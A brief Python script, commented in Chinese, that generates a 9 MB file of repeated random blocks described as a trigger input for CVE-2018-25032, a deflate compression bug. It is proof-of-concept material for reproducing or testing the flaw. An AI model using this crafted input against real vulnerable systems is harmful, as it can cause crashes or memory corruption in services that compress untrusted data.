#!/usr/bin/env python3
"""生成 CVE-2018-25032 触发输入：周期 30000 的随机块重复，制造大量距离≈30000 的 258 字节匹配。"""
import os
import sys

PERIOD = 30000      # < 32506（deflate 允许的最大距离），落在 fixed 距离码 13 extra bits 区间
REPEAT = 300        # 30000*300 = 9 MB

data = os.urandom(PERIOD) * REPEAT
out = sys.argv[1] if len(sys.argv) > 1 else "input.bin"
with open(out, "wb") as f:
    f.write(data)
print(f"wrote {out}: {len(data)} bytes, period={PERIOD}")
